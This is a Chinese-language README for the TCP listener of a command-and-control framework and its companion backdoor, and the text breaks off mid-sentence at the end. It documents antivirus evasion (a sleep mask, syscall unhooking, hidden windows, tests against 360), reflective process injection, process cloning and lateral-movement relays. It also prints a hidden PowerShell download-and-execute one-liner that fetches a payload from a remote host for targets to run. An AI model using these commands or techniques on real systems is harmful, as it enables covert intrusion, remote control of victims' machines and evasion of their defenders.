# TCP 监听器节点（`tcp-listener`，`spec=tcp/v1`）

生产取向的 TCP 协议监听器节点：`kind=listener` + `spec=tcp/v1`，数据面走 XTLP/1
（`xuantong/tcpproto`）。master 通过 gRPC 管理主机与任务，被控端（后门）通过 TCP
数据面回连；master 不关心 TCP 侧的帧、握手与加密。

```
master ──gRPC 7970（单令牌鉴权）──▶ 本节点 ──TCP 27901（XTLP/1，AES-256-GCM）──▶ 后门
```

- 当前版本：**1.9.2**（见 [`VERSION`](VERSION) / [`CHANGELOG.md`](CHANGELOG.md)）
- 安装包：`xt-package/1` 标准包，发布在 [`listener_tcp` release](https://github.com/pkcn445/xuantong_worker/releases)；安装说明见 [`packaging/README-package.md`](packaging/README-package.md)

### 1.9.2 变更摘要

- **Sleep Mask 改为 Cobalt Strike 风格的 in-thread 模型**：参考 CS `sleep_mask`
  （Beacon 线程自己执行 mask → sleep → unmask；不创建独立掩码线程；只处理显式
  映像节/堆记录，而非整个私有内存），新增 `maskcall_windows_amd64.s`，在调用方
  Go 线程上直接进入机器码完成加密/休眠/解密；Go 侧只负责预挂起其它线程、静置
  与线程集合校验。消除了掩码线程 TEB/栈、等待竞态和 Go runtime 在阻塞系统调用
  期间新起 M 线程的问题。
- **默认堆模式 `auto` 改为 `needles`**：只加密敏感字符串页 + 映像节；`full`
  显式 opt-in（全私有堆加密仍可能把新 OS 线程栈/系统私有页一并加密，实测约
  30s 偶发崩溃）。生成载荷恢复默认开启 Sleep Mask；`tcp.json` 的
  `lateral.builder.disable_sleep_mask=true` 可关闭。
- 验证：Win11 本地 in-thread + needles 多轮 100s 通过；Win10 19045 + 360
  （360Tray/ZhuDongFangYu/safesvr 运行中）默认生成载荷、默认文件名直接 WMI
  启动 >10min（含监听器升级重启重连）并完成 `whoami`/A2；详见 [`CHANGELOG.md`](CHANGELOG.md) 与
  [`beacons/beacon-tcp/HARDENING.md`](beacons/beacon-tcp/HARDENING.md) §2.2。

### 1.9.1 变更摘要

- **缓解睡眠混淆竞态，并让生成载荷默认关闭睡眠混淆以规避偶发掉线**：表现为
  上线后执行一条指令或约 20–30 秒静默退出（`0xC0000005` / `0xC0000096` /
  `0xC000001D` / `0xC0000409`）。睡眠混淆侧已加固：调用方预挂起其它线程并
  静置、挂起前后线程集合校验、掩码线程/整段线程栈保留区排除、调用方纳入挂起
  列表；但“检查后新起 OS 线程”的残余竞态仍未完全消除，因此 **1.9.1 起生成
  载荷默认写入 `disable_sleep_mask=true`**。需要时在 `tcp.json` 的
  `lateral.builder` 下设置 `"enable_sleep_mask": true` 显式开启（风险自担），
  手工 `beacon.json` 行为不变。验证：Win10 19045 + 360 14.0.1.1530
  （`360Tray`/`ZhuDongFangYu` 运行中）默认生成载荷、默认文件名直接 WMI 启动
  稳定运行 90s 并完成 `whoami`/A2；详见
  [`CHANGELOG.md`](CHANGELOG.md) 与 [`beacons/beacon-tcp/HARDENING.md`](beacons/beacon-tcp/HARDENING.md) §2.2。

### 1.9.0 变更摘要

- **注入/克隆载荷支持 x86 目标**：`windows_shellcode` 在 `windows/amd64` 与
  `windows/386` 目标上均可生成（菜单启用、按 `arch` 现场编译对应后门，PE32+/PE32
  整份映像转 hex）；产物元数据架构段使用实际目标架构。`windows/arm64` 与 Linux
  仍禁用并给出可读原因。
- **配套后门 x86 注入/克隆**：x64 后门可向 WOW64 x86 目标注入/克隆 PE32 载荷，
  386 后门向 x86 目标注入/克隆 PE32；`proc_inject_v1` / `proc_clone_v1` 在
  windows/386 构建上同样声明；进程快照逐进程上报真实架构（`x86`/`x64`，
  `proc_arch_v1`）；BOF / bof-pe 插件仍仅 windows/amd64 后门支持。
- **master 按目标进程架构自动选型**：`host.inject` / `host.clone` 依据目标进程架构
  向本节点请求 `amd64` 或 `386` 的 `windows_shellcode`；x64 主机可覆盖 x64 与
  x86 目标，x86 主机仅覆盖 x86 目标。

### 1.8.3 变更摘要

- **生成载荷注入完整配置**：`trojan` / `windows_shellcode` / 横向叶子从文件节点
  `meta_json` 写入 `file_node.plugin_route`（0xA8 / 0xA5）与 `file_node.push_route`
  （0xA6），并补齐 `sleep_seconds` / `jitter_percent` / `startup_delay_seconds` /
  `sleep_mask_heap` 默认值；缺路由时生成直接失败，不再产出插件/文件面不可用的载荷。
- **注入实例功能对齐正常二进制模板**：嵌入配置下 `-run-plugin`（bof-pe 子进程隔离）
  仍可达；反射/注入实例识别后 bof-pe 回退进程内执行并接入 0xAB 治理，不再把宿主 exe
  当子进程拉起；反射实例不再调用 `hideConsoleWindow()` 影响宿主控制台。`-mask-test`
  仍只在手工空配置构建中可用（避免自检 marker/调试串进入生成载荷）。
- **修复** shellcode 注入实例 0xA8 报「未配置插件拉取路由（file_node.plugin_route）」
  以及生成载荷 PE 插件隔离失效（子进程退化成普通 beacon）的问题。

### 1.8.2 加固摘要

- **生成的 Windows 载荷默认无控制台窗口**：编译期 `-H=windowsgui`（PE 子系统 = GUI），
  运行期不调用窗口隐藏 API；生成器菜单保留 `console` 编译选项供调试。
- **子进程不弹窗**：命令执行、终端、插件与插件子进程统一 `CREATE_NO_WINDOW` +
  `STARTF_USESHOWWINDOW/SW_HIDE`。
- **配套后门抗行为检测**：关键远程操作走 Nt 直接系统调用（unhook + 间接 syscall）、
  Sleep Mask（映像与堆加密，空闲启用/任务期间降级）、0xA2 进程快照无子进程、
  Win7 掩码线程栈/TEB 竞态修复。
- 详细设计与验证见 [`beacons/beacon-tcp/HARDENING.md`](beacons/beacon-tcp/HARDENING.md)。
- 面向后续监听器的复用指南、实测边界与验收检查单见
  [`docs/tcp-listener-evasion-guide.md`](../../docs/tcp-listener-evasion-guide.md)。

## 0. 目录与 SDK 的关系

本实现包含**监听器节点 + 配套后门 + 线协议模块**，三者同目录收录、一起演进，
不再分散到 SDK 示例里：

- 节点实现：本目录（`package main`，`module xuantong/tcplistener`）；
- 配套后门：`beacons/beacon-tcp/`（`module xuantong/tcpbeacon`，go 1.20，
  Windows 7 可用），由本节点的载荷生成功能现场编译投放；
- 线协议：`beacons/tcpproto/`（`module xuantong/tcpproto`，go 1.20），监听器与
  后门共用的 XTLP/1 帧/握手/加密/任务解析。

`go.mod` 通过 `replace xuantong/tcpproto => ./beacons/tcpproto` 引用线协议模块
（后门侧为 `../tcpproto`），**不依赖 SDK 交付包里的副本**。唯一的 SDK 依赖是
`xuantong/sdk`（workersdk 等共享底座）：SDK 源码**不随本仓库提交**（避免把 SDK
源码、依赖与 vendor 混进节点实现），构建前放到**仓库根**的 `sdk/` 目录（仓库根
`.gitignore` 已忽略 `/sdk/`）：

```bash
# 方式一：平台交付包里的 SDK.zip 解压到 xuantong_worker/sdk
# 方式二：从主仓复制（SDK 与主仓同源）
git clone https://github.com/pkcn445/xuantong /tmp/xuantong
cp -a /tmp/xuantong/sdk <仓库根>/sdk
```

目录结构：

```
listener/tcp-listener/
  README.md              # 本文件（协议、构建、能力、配置、限制）
  VERSION CHANGELOG.md   # 节点版本与变更记录
  main.go  service.go …  # 节点实现（package main）
  shellcode.go           # Windows x64/x86 注入载荷（PE 映像 hex，供 0xB4/0xA3）
  *_test.go              # 单元 / 协议 / 集成测试
  go.mod  go.sum         # 独立 Go module（xuantong/tcplistener）
  config.example.json    # 节点配置（config.json）无密钥模板
  tcp.example.json       # 数据面配置（tcp.json）字段示例
  beacons/               # 配套后门与线协议（随实现目录一起提交）
    beacon-tcp/          #   配套后门（go 1.20；含 config_default.go 编译模板）
    tcpproto/            #   XTLP/1 线协议模块（监听器与后门共用）
  packaging/             # xt-package/1 打包与安装
    package.sh  install.sh  uninstall.sh  install-systemd.sh
    config.template.json  xt-listener.service  README-package.md
  tools/                 # 配套工具（不入安装包）
    maskscan/            #   Sleep Mask 外部验证器（Windows）
    stage1/              #   极小分阶段 shellcode（可选投放器）
```

注入/克隆载荷是**编译产物（windows/amd64 或 windows/386 PE 映像）的 hex 文本**：后门取件后
校 sha256、解码，并按 PE 反射加载注入目标进程（不落盘、不依赖外部 shellcode
工具链）。本节点不携带第三方 donut/PE 解析代码，只依赖 SDK 与标准库。

## 1. 构建

要求 Go 1.27（[`go.mod`](go.mod) 声明 `go 1.27`）。

```bash
# 前置：SDK 已放到 <仓库根>/sdk（见上一节）
cd listener/tcp-listener

# 当前平台构建（本地调试用）
go build -trimpath -ldflags "-s -w" -o dist/xt-listener .

# Linux/amd64 节点二进制（部署用）
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 \
  go build -trimpath -ldflags "-s -w" -o dist/xt-listener .

# 自检
gofmt -l .
go vet ./...
go test ./...
```

> 单元测试里的**编译集成用例**使用随仓库提交的配套后门源码树
> `beacons/beacon-tcp`（无需额外放置 SDK 示例），可直接跑全量；也可用
> `XT_BEACON_SRC=<beacon-tcp 源码目录> go test ./...` 指向任意 checkout。

配套后门与线协议模块可独立构建（后门锁 go 1.20：Win7 目标必须用 1.20 工具链）：

```bash
# 配套后门：Windows（Win7 用 go 1.20 交叉编译）/ Linux
cd beacons/beacon-tcp
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 /path/to/go1.20/bin/go build -trimpath -ldflags "-s -w" -o dist/beacon.exe .
GOOS=windows GOARCH=386 CGO_ENABLED=0 /path/to/go1.20/bin/go build -trimpath -ldflags "-s -w" -o dist/beacon-386.exe .
CGO_ENABLED=0 GOOS=linux go build -o dist/beacon .

# 线协议模块自检
cd ../tcpproto && go test ./...
```

## 2. 打包与安装

```bash
# 打 xt-package/1 标准安装包（linux/amd64）→ dist/
cd listener/tcp-listener
bash packaging/package.sh
# 产物：
#   dist/listener_tcp-v1.9.2-linux-amd64.tar.gz
#   dist/SHA256SUMS.txt

# 目标机上：
tar -xzf listener_tcp-v1.9.2-linux-amd64.tar.gz
cd tcp-listener
sudo XT_RPC_LISTEN=0.0.0.0:7970 XT_LISTEN_DATA=0.0.0.0:27901 sh ./install.sh

# 卸载（停服务 + 删单元；--purge 连安装目录一起删）：
sudo sh ./uninstall.sh
```

> 安装包内置 `beacons/`（配套后门源码 + 线协议模块）：安装器会把
> `lateral.builder.beacon_src` 预填为 `<安装目录>/beacons/beacon-tcp`，
> 并自动探测系统 Go 填 `go_bin`/`work_dir`——装完即可在 master 直接生成载荷
> （见安装说明 §8），**不需要再单独放置 SDK 源码**。

安装脚本负责 `--init` 引导、配置落盘、systemd 服务化、就绪判定与 `xt-deploy/1`
部署结果（末行 JSON 含 16 位接入密钥）。完整参数、配置字段、升级/回滚/排障见
[`packaging/README-package.md`](packaging/README-package.md)。

手工部署（不走安装包）：

```bash
# 1) 初始化（幂等）：写配置、key.txt、tcp.json；--init 不绑定端口
./xt-listener --init --config /opt/xuantong/tcp-listener/config.json \
  --set name=tcp-listener \
  --set rpc_listen=0.0.0.0:7970 \
  --set listen=0.0.0.0:27901 \
  --set public_addr=<节点对后门可达的地址>:27901

# 2) 起服务（单元模板见 packaging/xt-listener.service）
install -m 0644 packaging/xt-listener.service /etc/systemd/system/xt-listener.service
systemctl daemon-reload && systemctl enable --now xt-listener

# 3) 查看接入密钥（启动横幅里也会打印一次）
cat /opt/xuantong/tcp-listener/key.txt
```

> `--set listen=` 决定**数据面**端口：首次初始化时 SDK 配置还不存在，必须在这时给；
> 之后 `tcp.json` 的 `listen` 优先级更高。`--init` / `--regen-key` 只写配置就退出，
> `--set` 只能与 `--init` 一起用。

## 3. 两个配置文件

| 文件 | 归谁 | 内容 | 权限 |
|---|---|---|---|
| `config.json`（手工部署时缺省名 `listener_sdk.json`） | SDK（`--init` 生成） | `name` / `rpc_listen` / `rpc_addr` / `public_addr` / `listen` / `keys.access_key` | 0600 |
| `key.txt` | SDK（唯一事实来源） | 16 位接入密钥（master 添加节点时填它） | 0600 |
| `tcp.json` | 本节点 | `listen`（数据面监听）、`psk`（与后门共享的唯一长期秘密）、可选 `allow_from` / `max_sessions`、`lateral`（横向链路段，见 §6） | 0600 |

优先级：`tcp.json.listen` > `config.json.listen` > `0.0.0.0:27901`。
首次启动时若 `tcp.json` 不存在会自动生成（随机 32 字节 PSK，写 hex）。

> PSK 绝不进 `meta_json` / `capability_json` / 日志 / 任务摘要 / 错误信息。
> `lateral.node_secret` 与 `lateral.route` 同样只在 `tcp.json` 里，节点不会在
> 主动生成以外的地方再落一份。

字段示例：[`config.example.json`](config.example.json)、[`tcp.example.json`](tcp.example.json)。

## 4. master 侧

前端「节点管理 → 添加」：IP = 节点可达 IP，端口 = `rpc_listen` 的端口，密钥 = `key.txt` 内容。
添加后点「探活」，台账里应看到：

- `kind=listener`、`spec=tcp/v1`、`features=["console_v1","host_command_v1","builder_v1"]`；
- 能力清单 31 个操作（基础；载荷生成常驻声明，不依赖横向链路开关，见 §5）；
- `meta_json.extra` 里 `transport=tcp` / `proto=xtlp/1` / `port=<数据面端口>`。

启用横向链路后（`tcp.json` 的 `lateral.enabled=true`）另外多出：

- `features=["console_v1","host_command_v1","builder_v1","lateral_v1"]`；
- 能力清单 36 个操作（新增 `host.lateral.list/create/start/close/remove` 5 项；
  `implant.menu` / `implant.generate` 已在基础清单里，不随开关变化）；
- `meta_json.extra.lateral.protocol=xt-lateral/v1`、`relay=<中继端口>`、`route=<随机路由>`。

## 5. 已实现 / 未实现

| 能力 | 状态 | 说明 |
|---|---|---|
| 9 个必需方法 | ✅ | 列表/详情/下发/结果/清空/目录/备注/移除/回连地址 |
| `ListHostsPaged` | ✅ | 节点侧关键字、状态过滤与统计（`all/online/offline` 为关键字过滤后口径） |
| `ConsoleExec` | ✅ | `hosts` / `sessions` / `stats` / `kick <host>` / `payload`（见 §7）；`help` 由 SDK 渲染 |
| payload 下载服务（控制台命令） | ✅ | CS Scripted Web Delivery 风格：`payload <端口>` 开放下载端口并返回 PowerShell 上线指令，范围只在节点自身（不新增 RPC / 不改 master / 不进能力清单） |
| `HostExec` | ✅ | 固定 `shell`（0xA1）、`execute`（0xB2）；扩展 `sleep`（0x002）、`dir`（0xA4）、`proc`（0xA2）、`plugin list` / `plugin kill <编号>`（0xAB）、`peers`（本地输出） |
| `plugin.load` | ✅（含后门执行） | 监听器对 0xA8 完全透明、凭据段脱敏；配套后门负责取件与 bof/pe/elf/exe 执行（bof/pe 仅 windows/amd64 后门支持，见 §10） |
| 文件投递 / 回传（0xA5 / 0xA6） | ✅（含后门执行） | 节点只做不透明中转；后门走拉取落地 / 推送回传（需 file 节点路由配置） |
| 横向链路（4 个可选方法） | ✅（按配置开关） | `tcp.json` 的 `lateral.enabled=true` 时启用；未启用时回 `UNIMPLEMENTED`、不声明能力（fail-closed）。见 §6 |
| Builder / 载荷生成 | ✅（常驻） | 常驻装配、不依赖横向链路开关：需要 Go 工具链与后门源码树（安装包自带 `beacons/beacon-tcp`）；缺任一项时菜单返回 `available=false` + 可读原因，注入/克隆仍由 master 按主机 caps fail-closed 门控。载荷菜单含 `trojan`、`lateral_leaf` 与 **`windows_shellcode`**（注入/克隆载荷，按 `arch` 支持 windows/amd64 与 windows/386；见 §5.1） |
| 插件治理（0xAB） | ✅（含后门执行） | 后门维护运行中插件登记表并响应 `list` / `kill\|<编号>`；后门声明 `plugin_ctl_v1` 后节点才放行 |
| 超级终端（0xB3 / `dp_key_v1`） | ✅（含后门执行） | 监听器对 0xB3 只是不透明中转；后门声明 `dp_key_v1` 并直连 pty 节点的终端 WebSocket（字节流不经本节点/master） |
| 终止进程（0xAA / `host.proc.kill`） | ✅（含后门执行） | 后门声明 `proc_kill_v1` 后 master 才下发；后门自身 PID / 系统 PID 双端护栏 |
| 注入 Shellcode（0xB4 / `host.inject`） | ✅（含后门执行） | 需 Windows 主机（x64 主机支持 x64/x86 目标，x86 主机仅 x86 目标）+ 后门 `proc_inject_v1` + 所选 file 节点；master 按目标架构调 `GeneratePayload(windows_shellcode, arch=amd64\|386)` 生成载荷并推 file 节点，再下发五段任务（见 §5.1） |
| 进程克隆（0xA3 / `host.clone`） | ✅（含后门执行） | 同上，另需后门 `proc_clone_v1`；以模板进程映像克隆新进程并注入载荷 |
| 端口转发（0xB5 / `proxy.forward.create`） | ✅（含后门/代理节点协作） | 转发由代理节点（`proxy/v1`）承载，本节点只把 master 拼好的 0xB5 六段原样中转；后门声明 `proxy_stream_key_v1`（socks5 另需 `proxy_socks_v1`）后 master 才下发 |
| 文件治理（0xA7 / 0xA9 / 0xB0 / 0xB1） | ✅（含后门执行） | 删除 / 压缩 / 改名 / 建目录，节点只做不透明中转；`host.file.delete` 等操作在 master 侧按危险操作审批 |
| 直接执行程序（0xB2 / `host.exec`） | ✅（含后门执行） | master「执行程序」入口；节点只做不透明中转 |

### 5.1 主机治理操作（注入 / 克隆 / 终止进程 / 端口转发 / 文件删除）

这几条能力由 **master 编排 + 后门执行**，节点侧只做两件事：声明能力清单、
把 master 拼好的任务内容原样入队（凭据段在任务摘要里脱敏）。因此本节点不需要
直接调用 file / proxy 节点的 RPC，也不需要持有它们的接入密钥——「通过 master
使用其他 worker」的边界是：**master 负责跨节点编排，节点负责本通道的中转**。

| 操作 | master 侧编排 | 本节点侧 | 后门侧 |
|---|---|---|---|
| 终止进程 `host.proc.kill` | 校验主机在线 + `proc_kill_v1` + PID 不在保护名单 → 下发 0xAA | 入队（内容=PID） | 终止目标 PID，回执 |
| 注入 `host.inject` | 校验 Windows 主机与目标进程架构（x64/x86）+ `proc_inject_v1` + file 节点 → 铸发推送凭据并在**本节点** `GeneratePayload(windows_shellcode, arch=amd64\|386)` → 确认产物 → 铸发 PULL 凭据 → 下发 0xB4 五段 | 按目标架构编译 windows/amd64 或 windows/386 后门 → 整份 PE 转 hex 文本 + 推送（产物落 file 节点）；入队 0xB4（凭据段脱敏） | 按 HTTP 拉取路由取回 hex → sha256 校验 → 解码 → PE 反射加载（PE32+ → x64 目标、PE32 → x86/WOW64 目标；重定位/导入表修复 + 入口线程）注入 |
| 进程克隆 `host.clone` | 同上（`proc_clone_v1`，下发 0xA3） | 同上 | 取模板进程完整映像路径与匹配架构 → 创建同名新进程 → 注入同一份载荷 |
| 端口转发 `proxy.forward.create` | 在代理节点 `CreateForward` → 拿到控制 WS 地址与 16 位 key → 下发 0xB5 六段 | 入队（第 2 段转发 key 脱敏） | 出站连代理节点控制 WS → 收到 open 帧后为目标拨号并开数据 WS 双向转发（字节流不经本节点/master） |
| 文件删除 `host.file.delete` | 危险操作审批 → 下发 0xA7 | 入队（内容=路径） | 删除目标文件 |

`windows_shellcode` 的产物语义（与平台内置监听器一致）：

- 载荷 = 按目标架构编译 `beacon_src` 得到的 windows/amd64 或 windows/386 可执行
  文件，整份 PE 映像以 **hex 文本**推给文件节点（sha256 / size 都按 hex 文本算）；
  后门取件后按 PE **反射加载**注入（`VirtualAllocEx` + 基址重定位 + 导入表修复 +
  入口线程），Windows 7（含 RTM）可用；
- 目标架构由 `GeneratePayloadReq.arch` 决定：`amd64` → PE32+（x64 进程），`386` →
  PE32（x86 进程，含 64 位系统上 WOW64 运行的 32 位目标）；菜单在 windows/arm64
  与非 Windows 目标上禁用并给出原因；推送元数据 `extra` 的架构段为实际 `arch`
  （`operator|amd64|beacon_id` / `operator|386|beacon_id`）；
- 同一份字节推**两处**：后门产物分区（trojan 凭据，登记溯源元数据，回填
  `object_key`）与常驻/中转分区（shellcode 凭据，回填 `shellcode_object_key`）；
  master 的注入编排用后者做存在性校验与 PULL 凭据铸发；
- 编译配置经 `-overlay` 注入（不走 argv），与手工 `beacon.json` 对齐：回连地址、
  PSK、**本次构建独立的随机 `beacon_id`**、运行参数（sleep/jitter/启动延迟/
  睡眠混淆堆模式）以及**文件节点路由**（`file_node.plugin_route` / `push_route`，
  来自 `file_meta_json` 的 `routes[1]` / `routes[2]`）。注入/克隆出来的实例必须
  能作为独立主机上线，同时具备与常规二进制相同的 0xA8 插件、0xA5 投递、0xA6
  回传能力；缺路由的生成请求会被拒绝，不再产出功能残缺的载荷；
- 注入实例的 bof-pe 插件（仅 windows/amd64 后门支持）：独立 exe 仍走子进程隔离；反射/注入实例因
  `os.Executable()` 指向宿主 exe，回退到进程内执行（接入 0xAB 输出/kill/单会话位），
  已知限制见 §10 与 `beacons/beacon-tcp/HARDENING.md`；
- 载荷只驻留内存/文件节点，不在节点本地留存；错误信息不含凭据、路由与 PSK。

依赖与门控（fail-closed）：

- 载荷生成（Builder）与注入/克隆编排**不依赖横向链路开关**：安装包内置配套后门
  源码树时，只要 Go 工具链可用即可在 master「载荷生成」直接生成；`lateral.enabled`
  只控制横向中继链路本身；
- 注入/克隆需要 **Windows 主机**、后门声明 `proc_inject_v1` / `proc_clone_v1`，
  且操作员在 master 选择一个可用的文件管理节点；任一项不满足 master 会在下发前拒绝；
- 注入/克隆按目标进程架构选载荷：x64 主机可注入/克隆 x64（`amd64`）与 x86（`386`）
  目标；x86 主机仅支持 x86 目标（x86 主机 + x64 目标会被拒绝并给出可读原因）；新后门
  通过 `proc_arch_v1` 逐进程上报 `x86`/`x64`，旧后门未声明时回退按主机 `cpu` 选择；
  目标 PID 不在最近一次进程快照或架构缺失时要求刷新进程列表；
- 端口转发需要代理节点声明的模式能力与后门 caps（`proxy_stream_key_v1`，
  `mode=socks5` 另需 `proxy_socks_v1`；`transport=lateral` 还要主机是内网叶子
  且后门 `proxy_relay_v1`，本 TCP 后门当前只实现 `direct`）；
- 文件删除/压缩/改名/建目录无主机 caps 门控，但 `host.file.delete` 在 master 侧
  属于危险操作（MCP 调用需人工审批）。

## 6. payload 下载服务（控制台命令，CS Scripted Web Delivery 风格）

节点控制台执行 `payload <端口>` 后，本节点在本地开放 HTTP 下载端口，并返回与
Cobalt Strike「Scripted Web Delivery」同形的 PowerShell 上线指令。支持多个端口
并存，`payload list` 列出当前已开启的全部链接。功能范围只在节点自身：不新增 RPC、
不改 master、不占能力清单，入口就是既有的 `worker.console.exec`。

```text
> payload 18080
[+] payload 下载端口已开放：http://203.0.113.10:18080（监听 0.0.0.0:18080）
[+] 载荷：xt-beacon-windows-amd64.exe（3.30 MB，sha256=…）
[+] 路由：/a（上线脚本）→ /3f2a9c…c1.exe（载荷）
[+] 来源限制：无（任意可达主机均可下载；用完执行 payload stop <端口> 关闭）

PowerShell 上线指令（CS 风格，复制到目标执行）：
powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://203.0.113.10:18080/a'))"
```

- 端口缺省监听 `0.0.0.0`，`--bind <IP>` 可改；对外地址缺省取 `config.json` 的
  `public_addr` 主机部分，可用 `--host <IP/域名>` 覆盖；
- `--path </a>` 改上线脚本路由（缺省与 CS 一致的 `/a`）；载荷路由每次启动随机生成；
- `--allow <IP或CIDR,...>` 限制可下载来源（缺省不限制），名单外来源返回 403；
- **多个端口可以并存**；同一端口重复执行且参数一致时幂等复用，参数变化才替换该端口；
- `payload list` 列出全部 HTTP 链接；`payload status` 列出全部服务详情；
  `payload stop [端口]` 关闭指定端口（不带端口即全部关闭）；`payload rebuild`
  重新编译载荷并热替换到所有端口；端口**不持久化**，节点重启即消失；
- 载荷由本节点编译，复用 `tcp.json` 的 `lateral.builder` 配置（`beacon_src` /
  `go_bin` / `target_go_bin` / `work_dir`）；配置了 `target_go_bin` 时按 Windows 7
  兼容工具链（go 1.20）编译；产物内嵌数据面回连地址与 PSK，**只驻留内存、不落盘**；
- 上线脚本单行、兼容 PowerShell 2.0/Win7：下载到 `%TEMP%` 后用 `cmd /c start /b`
  拉起（隐藏控制台，非交互会话关闭后仍存活）；
- 安全：命令输出与日志都不含 PSK；只有「上线脚本」「载荷」两条内存路由，未知路由
  404；请求日志只记来源 IP / 方法 / 路由。

## 7. 横向链路（`xt-lateral/v1`）

节点实现 `listenerworker.LateralProvider` 的四个可选方法，并终止 `xt-lateral/v1`
链路：叶子后门的控制面（XTLP/1）跑在链路流上，主机台账、任务队列、结果回写与直连
主机完全一致。

```
父级后门 ──0xB6 字节泵──▶ 中继端点（独立 TCP 端口）──▶ xt-lateral/v1 ──▶ 叶子后门
   │                        （节点终止 AEAD，stream 还原成连接）              │
   └──────────────────────── 叶子控制面（XTLP/1）跑在 stream 0 ────────────┘
```

配置（`tcp.json` 的 `lateral` 段）：

```json
{
  "lateral": {
    "enabled": true,
    "listen": "0.0.0.0:27902",
    "public_host": "203.0.113.10",
    "route": "<首启生成的 32 位随机路由>",
    "node_secret": "<首启生成的 32 字节秘密>",
    "max_links": 64,
    "max_depth": 4,
    "max_streams": 32,
    "pending_ttl_seconds": 3600,
    "offline_ttl_seconds": 86400,
    "builder": {
      "go_bin": "/usr/local/go/bin/go",
      "beacon_src": "/opt/xuantong/beacon-src/examples/beacon-tcp",
      "work_dir": "/opt/xuantong/build",
      "target_go_bin": "/opt/xuantong/go1.20/bin/go"
    }
  }
}
```

- `route` 与 `node_secret` **首启自动生成并落盘**，重启复用：路由变了父级手里的中继
  地址就失效，`node_secret` 变了所有未撤销的链路都失效（`link_key` / `relay_key`
  都由它派生）；
- `public_host` 是中继端点对外可达的地址；缺省取 `config.json` 的 `public_addr` 的主机部分；
- `builder.beacon_src` 指向 beacon 源码树（编译叶子载荷用）；`builder.target_go_bin`
  是 Windows 7 目标的 go 1.20 工具链（Go 1.21 起不支持 Win7）；
- 启用后需要重启节点（配置在启动期读）。

操作流程：master「创建链路」→ 节点编译叶子载荷（内嵌 `link_id` / `link_key`）→
「启动链路」→ 父级后门执行 0xB6 连中继端点并拨叶子 → 叶子在链路上完成握手上线
（台账里 `entry=lateral`、`depth=n`）→ 「关闭链路」撤链路。

### 与规范的形态偏差（务必知悉）

规范 `sdk/spec/lateral-movement.md` §8.1 要求中继端点挂在控制面同一 HTTP(S) 服务上
（随机路径的 WebSocket）。**本节点是 XTLP/1 over TCP，没有 HTTP 服务面**，因此中继
端点是**独立 TCP 端口**：

| | 规范 | 本节点 |
|---|---|---|
| 端点 | HTTP 上的随机路径 WebSocket | 独立 TCP 端口（`lateral.listen`） |
| 凭据 | HTTP 头 `X-XT-Relay-Key` / `X-XT-Edge-Id` | 握手行第 5/6 段（route / relay_key） |
| 0xB6 第 3 段 | `ws://…` | `tcp://<host>:<port>/<route>` |
| 错误码 | WebSocket 关闭码 4001-4006 | 同一套数值，改为错误行 `error|<code>|<reason>` |

其余语义（随机路由、per-link 凭据、常数时间比较、伪装响应、状态机、密钥派生、主机
归属计算）与规范一致。

## 8. 主机信息字段口径（与平台内置实现对齐）

master 控制台的「主机详情」与「主机列表」直接展示这些字段，口径以**平台内置实现**
为准：

| 字段（proto） | 口径 | 实现位置 |
|---|---|---|
| `local_ip` | 后门自报的**本机出口 IP**（后门按平台 `GetLocalIp()` 口径探测，失败报「未知」） | 配套后门 `config.go` |
| `remote_ip` | **出口 IP**，由节点按连接口径确定，不采信后门自报：直连 = 节点看到的对端 IP；横向叶子 = 链路父级主机的出口 IP（逐级继承） | `ingress.go: remoteIPOf()`、`lateralrelay.go: lateralParentIP()` |
| `code_type` | **编译语言**，恒为 `"Golang"`（架构在 `cpu` 字段） | 配套后门 |
| `alive_time` | **最近一次心跳**的 Unix 秒：每次 POLL / PING / 结果回写都刷新；离线后保留最后一次心跳 | `ledger.go: touch()` |
| `sleep_time` | 后门如实自报的心跳间隔；0x002 改间隔后随下一次 POLL（以及当次 RESULT）刷新 | `ledger.go: touch()` + `ingress.go` RESULT 分支 |
| `caps` | 后门如实声明，原样透传（master 据此 fail-closed 门控任务类型） | `ledger.go: applyHostInfo` |

> 平台前端的主机**列表页表格本身没有独立的 IP 列**——IP 只在**主机详情页**显示
> 两行「主机本地 IP」/「出口 IP」；列表页主单元格副标题优先显示 `entry_addr`，
> 其次 `local_ip`。因此本节点保证这两个字段取值正确。

## 9. 错误语义

- 业务失败（主机不存在、主机离线、队列满、参数非法）→ `ok=false` + 可读 `message`，gRPC error 为 nil；
- 未实现的可选方法 → `codes.Unimplemented`；
- 错误密钥 → `UNAUTHENTICATED`；
- **从不**用 `Unavailable` / `Internal` / `Unknown` 表达业务失败（会被 master 记为节点离线）。

## 10. 已知限制

1. **队列上限 50 条/主机**：满了回 `ok=false`（不静默丢弃）。未回结果的任务在**重连后
   重新派发**（至少一次语义）——断链时结果没回来的任务会再执行一次。
2. **离线主机不接任务**：无活动会话时 `SendCommand` 直接业务失败，避免任务永远停在「排队中」。
3. **目录内容格式按 master 契约**：`GetFileDir.content` 是 `[[目录项...],[文件项...]]`，
   每项 `名称*大小*权限`；**大小是人类可读串**（`0 B` / `2.72 KB`），与内置实现逐项一致。
4. **中文输出编码**：后门送上来的是 GBK（中文 Windows）时，节点侧转 UTF-8（GB18030 解码）；
   文件名在 JSON 里无法承载的非法 UTF-8 由后门 `b64:` 转义、节点侧还原。进程快照同样
   先归一再进 proto（非法 UTF-8 会让整个 `ListHosts` 序列化失败）。
5. **`ModConfig` 只回写 `config.json` 的 `public_addr`**：`GetStatus.meta_json` 由 SDK 在
   启动时组装，master 看到新值需重启节点或重新探活。
6. **单进程内存台账**：重启后主机记录与任务日志清空（后门会自动重连并重新上线）。
7. **配套后门必须在 Win7 上用 Go ≤ 1.20 编译**：Go 1.21 起不再支持 Windows 7，用新版
   工具链编出来的二进制在 Win7 上**启动即挂**（无任何输出）。`go.mod` 里的 `go 1.20`
   只约束语言与标准库版本，**不约束运行时**——必须真的用 1.20 的工具链交叉编译。
8. **payload 下载服务是明文 HTTP、无鉴权**：只应在需要投放时短开短关（`payload stop`），
   并尽量配合 `--allow` 来源白名单；载荷路由随机但不应被当作访问控制。
9. **横向链路台账只在内存里**：节点重启后链路记录清空，由 master 重新创建链路并下发
   0xB6 恢复；只支持 TCP 传输与 `bind` / `reverse` 两个方向；数据面代拨（OPEN(connect)）
   未开放。
10. **载荷生成需要 Go 工具链**：安装包自带配套后门源码树
    （`<安装目录>/beacons/beacon-tcp`，含其 replace 的 `tcpproto` 模块），只需
